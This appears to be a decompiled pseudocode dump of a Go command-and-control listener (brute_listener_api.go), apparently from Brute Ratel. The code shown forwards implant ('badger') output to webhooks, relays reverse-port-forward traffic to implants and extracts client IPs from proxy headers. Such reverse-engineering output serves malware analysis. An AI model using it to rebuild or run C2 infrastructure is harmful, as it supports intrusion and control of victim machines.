    v68 = (uint8 *)v110._0;
    p_bytes.Buffer = (bytes.Buffer *)runtime.newobject(&RTYPE_bytes.Buffer);
    p_bytes.Buffer->buf.len = v110._1;
    p_bytes.Buffer->buf.cap = v110._2;
    if ( dword_B89DB0 != 0 )
    {
      v27 = runtime.gcWriteBarrier1();
      v26 = v68;
      *v27 = v68;
    }
    else
    {
      v26 = v68;
    }
    p_bytes.Buffer->buf.array = v26;
    v102 = `net/http.(*Client).Post`(
             v69,
             v79,
             v81,
             "application/json",
             16,
             `go.itab.*bytes.Buffer,*io.Reader`,
             p_bytes.Buffer);
    result = v102._0;
    if ( v102._1 != 0 )
    {
      v107 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v102._1 + 24LL))(v28);
      v74 = (uint8 *)v107._0;
      v76 = 0;
      v77 = 0;
      v29 = runtime.convTstring(v79, v81);
      *(_QWORD *)&v76 = &RTYPE_string;
      *((_QWORD *)&v76 + 1) = v29;
      v30 = runtime.convTstring(v74, v107._1);
      *(_QWORD *)&v77 = &RTYPE_string;
      *((_QWORD *)&v77 + 1) = v30;
      v103 = fmt.Sprintf("Webhook error (%s): %s", 22, &v76, 2, 2);
      v74 = (uint8 *)v103._0;
      `p_struct { F uintptr; .autotmp_45 string }` = (`struct { F uintptr; .autotmp_45 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_45 string }`);
      `p_struct { F uintptr; .autotmp_45 string }`->.F = (uintptr)main.webhook_connect.func1;
      `p_struct { F uintptr; .autotmp_45 string }`->.autotmp_45.len = v103._1;
      if ( dword_B89DB0 != 0 )
      {
        v32 = runtime.gcWriteBarrier1();
        v31 = v74;
        *v32 = v74;
      }
      else
      {
        v31 = v74;
      }
      `p_struct { F uintptr; .autotmp_45 string }`->.autotmp_45.str = v31;
      return runtime.newproc(`p_struct { F uintptr; .autotmp_45 string }`);
    }
  }
  else
  {
    v17 = v89;
    if ( v89 >= 70 )
    {
      v19 = runtime.memequal(
              v89 + v87 - 70,
              "+-------------------------------------------------------------------+\n",
              70);
      v17 = v89;
      v18 = v19;
      `p_net/http.Client` = v69;
    }
    else
    {
      v18 = 0;
    }
    if ( v18 != 0 && v17 < 0x46 )
      runtime.panicSliceAlen(`p_net/http.Client`, v14, v17 - 70);
    v109 = runtime.stringtoslicebyte(v65);
    v101 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v109._0, v109._1, v109._2);
    v74 = (uint8 *)v101._0;
    memset(v78, 0, 96);
    runtime.mapiterinit(&`RTYPE_map[string][]uint8`, qword_B591D8, v78);
    while ( v78[0] != 0 )
    {
      v60 = *(_QWORD *)(v78[1] + 8LL);
      v72 = *(_QWORD *)v78[0];
      v66 = *(_QWORD *)v78[1];
      v61 = *(_QWORD *)(v78[0] + 8LL);
      v33 = runtime.makeslice(&RTYPE_uint8, 2 * v60, 2 * v60);
      v34 = 2 * v60;
      v35 = v66;
      v36 = 0;
      v37 = 0;
      while ( v36 < v60 )
      {
        v54 = *(_BYTE *)(v36 + v35);
        if ( v37 >= v34 )
          runtime.panicIndex(v37, v37, v34);
        *(_BYTE *)(v33 + v37) = a0123456789abcd[v54 >> 4];
        v55 = a0123456789abcd[v54 & 0xF];
        if ( v34 <= v37 + 1 )
          runtime.panicIndex(v37 + 1, v37, v34);
        *(_BYTE *)(v37 + v33 + 1) = v55;
        ++v36;
        v37 += 2LL;
      }
      v59 = runtime.slicebytetostring(v63, v33, v34)._0;
      v104 = strings.ToUpper(v59);
      if ( v104._1 == a11 && (unsigned __int8)runtime.memequal(a10, v104._0, a11) != 0 )
      {
        v56 = v61;
        v57 = v72;
        goto LABEL_38;
      }
      runtime.mapiternext(v78);
    }
    v56 = 0;
    v57 = 0;
LABEL_38:
    v62 = v56;
    v72 = v57;
    v70 = runtime.makemap_small(v56);
    v73 = runtime.convTstring(v83, v85);
    v38 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v70, "badger", 6);
    *v38 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v40 = runtime.gcWriteBarrier2();
      v39 = v73;
      *v40 = (void *)v73;
      v40[1] = (void *)v38[1];
    }
    else
    {
      v39 = v73;
    }
    v38[1] = v39;
    v73 = runtime.convTstring(v74, v101._1);
    v41 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v70, "badger_msg", 10);
    *v41 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v43 = runtime.gcWriteBarrier2();
      v42 = v73;
      *v43 = (void *)v73;
      v43[1] = (void *)v41[1];
    }
    else
    {
      v42 = v73;
    }
    v41[1] = v42;
    v73 = runtime.convTstring(v72, v62);
    v44 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v70, "main_cmd", 8);
    *v44 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v46 = runtime.gcWriteBarrier2();
      v45 = v73;
      *v46 = (void *)v73;
      v46[1] = (void *)v44[1];
    }
    else
    {
      v45 = v73;
    }
    v44[1] = v45;
    v111 = `encoding/json.Marshal`(&`RTYPE_map[string]interface {}`, v70);
    v67 = (uint8 *)v111._0;
    v99 = (bytes.Buffer *)runtime.newobject(&RTYPE_bytes.Buffer);
    v99->buf.len = v111._1;
    v99->buf.cap = v111._2;
    if ( dword_B89DB0 != 0 )
    {
      v48 = runtime.gcWriteBarrier1();
      v47 = v67;
      *v48 = v67;
    }
    else
    {
      v47 = v67;
    }
    v99->buf.array = v47;
    v105 = `net/http.(*Client).Post`(v69, v79, v81, "application/json", 16, `go.itab.*bytes.Buffer,*io.Reader`, v99);
    result = v105._0;
    if ( v105._1 != 0 )
    {
      v108 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v105._1 + 24LL))(v49);
      v74 = (uint8 *)v108._0;
      v76 = 0;
      v77 = 0;
      v50 = runtime.convTstring(v79, v81);
      *(_QWORD *)&v76 = &RTYPE_string;
      *((_QWORD *)&v76 + 1) = v50;
      v51 = runtime.convTstring(v74, v108._1);
      *(_QWORD *)&v77 = &RTYPE_string;
      *((_QWORD *)&v77 + 1) = v51;
      v106 = fmt.Sprintf("Webhook error (%s): %s", 22, &v76, 2, 2);
      v74 = (uint8 *)v106._0;
      `p_struct { F uintptr; .autotmp_46 string }` = (`struct { F uintptr; .autotmp_46 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_46 string }`);
      `p_struct { F uintptr; .autotmp_46 string }`->.F = (uintptr)main.webhook_connect.func2;
      `p_struct { F uintptr; .autotmp_46 string }`->.autotmp_46.len = v106._1;
      if ( dword_B89DB0 != 0 )
      {
        v53 = runtime.gcWriteBarrier1();
        v52 = v74;
        *v53 = v74;
      }
      else
      {
        v52 = v74;
      }
      `p_struct { F uintptr; .autotmp_46 string }`->.autotmp_46.str = v52;
      return runtime.newproc(`p_struct { F uintptr; .autotmp_46 string }`);
    }
  }
  return result;
}


/* ---- main.webhook_connect.func1  @ ./brute_listener_api.go:4171  ---- */


/* ---- main.webhook_connect.func2  @ ./brute_listener_api.go:4191  ---- */


/* ---- main.process_badger_output  @ ./brute_listener_api.go:4196  ---- */


/* ---- main.process_badger_output.func1  @ ./brute_listener_api.go:4791  ---- */


/* ---- main.process_badger_output.func2  @ ./brute_listener_api.go:4798  ---- */


/* ---- main.process_badger_output.func3  @ ./brute_listener_api.go:4801  ---- */


/* ---- main.process_badger_output.func4  @ ./brute_listener_api.go:4804  ---- */


/* ---- main.process_badger_output.func5  @ ./brute_listener_api.go:4828  ---- */


/* ---- main.process_badger_output.func6  @ ./brute_listener_api.go:4831  ---- */


/* ---- main.process_badger_output.func7  @ ./brute_listener_api.go:4835  ---- */


/* ---- main.process_badger_output.func8  @ ./brute_listener_api.go:4838  ---- */


/* ---- main.process_badger_output.func9  @ ./brute_listener_api.go:4854  ---- */


/* ---- main.process_badger_output.func10  @ ./brute_listener_api.go:4860  ---- */


/* ---- main.process_badger_output.func11  @ ./brute_listener_api.go:4889  ---- */


/* ---- main.process_badger_output.func12  @ ./brute_listener_api.go:4895  ---- */


/* ---- main.process_badger_output.func13  @ ./brute_listener_api.go:5028  ---- */
// main.process_badger_output.func13
__int64 __golang main.process_badger_output.func13(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Error reading keylogger pointer", 31);
}


/* ---- main.process_badger_output.func14  @ ./brute_listener_api.go:5116  ---- */


/* ---- main.process_badger_output.func15  @ ./brute_listener_api.go:5346  ---- */


/* ---- main.process_badger_output.func16  @ ./brute_listener_api.go:6569  ---- */


/* ---- main.process_badger_output.func17  @ ./brute_listener_api.go:7242  ---- */


/* ---- main.process_badger_output.func18  @ ./brute_listener_api.go:7248  ---- */


/* ---- main.process_badger_output.func19  @ ./brute_listener_api.go:7254  ---- */


/* ---- main.process_badger_output.func20  @ ./brute_listener_api.go:7259  ---- */


/* ---- main.rportfwd_recv  @ ./brute_listener_api.go:7346  ---- */
// main.rportfwd_recv
__int64 __golang main.rportfwd_recv(void *a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5, __int64 a6)
{
  __int64 v6; // r14
  __int64 v7; // rax
  __int64 v8; // rbx
  __int64 v10; // rax
  __int64 v11; // rbx
  __int64 v12; // rcx
  __int64 i; // [rsp+1Ah] [rbp-38h]
  __int64 v14; // [rsp+22h] [rbp-30h]
  __int64 (__golang *v15)(int, int, int, int, int, int, int, int, int, char); // [rsp+2Ah] [rbp-28h] BYREF
  _QWORD v16[2]; // [rsp+32h] [rbp-20h] BYREF
  __int64 (**v17)(void); // [rsp+42h] [rbp-10h]
  void *v18; // [rsp+5Ah] [rbp+8h]
  void *v19; // [rsp+5Ah] [rbp+8h]
  __int64 v20; // [rsp+62h] [rbp+10h]
  __int64 v21; // [rsp+62h] [rbp+10h]
  __int64 v22; // [rsp+6Ah] [rbp+18h]
  __int64 v23; // [rsp+6Ah] [rbp+18h]
  __int64 v24; // [rsp+72h] [rbp+20h]
  __int64 v25; // [rsp+72h] [rbp+20h]
  __int64 v26; // [rsp+7Ah] [rbp+28h]
  __int64 v27; // [rsp+82h] [rbp+30h]
  __int64 v28; // [rsp+82h] [rbp+30h]
  _2__QWORDs v29; // 0:kr00_16.16
  _2__QWORDs v30; // 0:kr10_16.16
  _2__QWORDs v31; // 0:kr40_16.16
  _2__QWORDs v32; // 0:kr50_16.16
  _2__QWORDs v33; // 0:kr60_16.16
  _2__QWORDs v34; // 0:kr70_16.16
  _3__QWORDs v35; // 0:krA8_24.24

  while ( (unsigned __int64)v16 <= *(_QWORD *)(v6 + 16) )
  {
    v19 = a1;
    v21 = a2;
    v23 = a3;
    v25 = a4;
    v26 = a5;
    v28 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v19;
    a2 = v21;
    a3 = v23;
    a4 = v25;
    a5 = v26;
    a6 = v28;
  }
  v14 = a5;
  v27 = a6;
  v18 = a1;
  v24 = a4;
  v22 = a3;
  v20 = a2;
  v15 = main.rportfwd_recv.func1;
  v16[0] = a5;
  v16[1] = a6;
  v17 = (__int64 (**)(void))&v15;
  v7 = runtime.makeslice(&RTYPE_uint8, 0x10000, 0x10000);
  for ( i = v7; ; v7 = i )
  {
    v35 = ((_3__QWORDs (__golang *)(__int64, __int64, __int64, __int64))*(_QWORD *)(v14 + 40))(
            v27,
            v7,
            0x10000,
            0x10000);
    v10 = v35._0;
    v11 = v35._1;
    v12 = v35._2;
    if ( v35._0 > 0 )
    {
      if ( v35._0 > 0x10000u )
        runtime.panicSliceAcap(v35._0, v35._1, v35._0);
      v29 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, i, v35._0, 0x10000);
      v30 = runtime.concatstring4(0, "sockettcp_send ", 15, v22, v24, &unk_910A68, 1, v29._0, v29._1);
      main.parse_bgr_cmd(
        (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
        6,
        v18,
        v20,
        (const char *)v30._0,
        v30._1,
        (__int64)&unk_84C120,
        3,
        1);
      v10 = v35._0;
      v12 = v35._2;
      v11 = v35._1;
    }
    if ( v11 != 0 )
      break;
    if ( v10 == 0 )
    {
      v31 = runtime.concatstring3(
              0,
              "[-] Server sent 0 bytes. Closing connection (rportfwd) [",
              56,
              v22,
              v24,
              &unk_90F030,
              1);
      main.badger_logger(v31._0, v31._1, v18, v20, 0);
      goto LABEL_15;
    }
  }
  if ( off_B4E000 != (RTYPE **)v11 )
    goto LABEL_13;
  if ( (unsigned __int8)runtime.ifaceeq(v11, v12, off_B4E008) == 0 )
  {
    v12 = v35._2;
    v11 = v35._1;
LABEL_13:
    v34 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v11 + 24))(v12);
    v32 = runtime.concatstring4(
            0,
            "[-] Error reading data from server (rportfwd) [",
            47,
            v22,
            v24,
            &unk_84C198,
            3,
            v34._0,
            v34._1);
    main.badger_logger(v32._0, v32._1, v18, v20, 0);
  }
  v33 = runtime.concatstring2(0, "sockettcp_send ", 15, v22, v24);
  main.parse_bgr_cmd(
    (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
    6,
    v18,
    v20,
    (const char *)v33._0,
    v33._1,
    (__int64)&unk_84C120,
    3,
    1);
LABEL_15:
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898F8);
  runtime.mapdelete_faststr(&`RTYPE_map[string]net.Conn`, qword_B590E0, v22, v24);
  v8 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F8, 1);
  if ( (_DWORD)v8 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898F8, v8);
  return (*v17)();
}


/* ---- main.rportfwd_recv.func1  @ ./brute_listener_api.go:7347  ---- */


/* ---- main.checkHeaderIp  @ ./brute_listener_api.go:7373  ---- */
// main.checkHeaderIp
_2__QWORDs __golang main.checkHeaderIp(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rbx
  __int64 v3; // rdx
  __int64 v4; // rsi
  __int64 v5; // rdx
  __int64 v6; // rsi
  __int64 v9; // [rsp+30h] [rbp-88h]
  _QWORD *v10; // [rsp+40h] [rbp-78h]
  __int64 v11; // [rsp+48h] [rbp-70h]
  _QWORD v12[13]; // [rsp+50h] [rbp-68h] BYREF
  __int64 v13; // [rsp+C0h] [rbp+8h]
  _2__QWORDs result; // 0:rax.8,8:rbx.8

  while ( (unsigned __int64)&v12[8] <= *(_QWORD *)(v1 + 16) )
  {
    v13 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v13;
  }
  v2 = *(_QWORD *)(a1 + 56);
  memset(v12, 0, 96);
  runtime.mapiterinit(&`RTYPE_net/http.Header`, v2, v12);
  while ( v12[0] != 0 )
  {
    v11 = *(_QWORD *)v12[0];
    v10 = *(_QWORD **)v12[1];
    v9 = *(_QWORD *)(v12[1] + 8LL);
    strings.ToUpper(*(_QWORD *)v12[0]);
    if ( strings.Index(15, v4, v3, "X-FORWARDED-FOR") >= 0 && v9 != 0 )
    {
      result._0 = *v10;
      result._1 = v10[1];
      return result;
    }
    strings.ToUpper(v11);
    if ( strings.Index(16, v6, v5, "CF-CONNECTING-IP") >= 0 && v9 != 0 )
    {
      result._0 = *v10;
      result._1 = v10[1];
      return result;
    }
    runtime.mapiternext(v12);
  }
  result._0 = 0;
  result._1 = 0;
  return result;
}

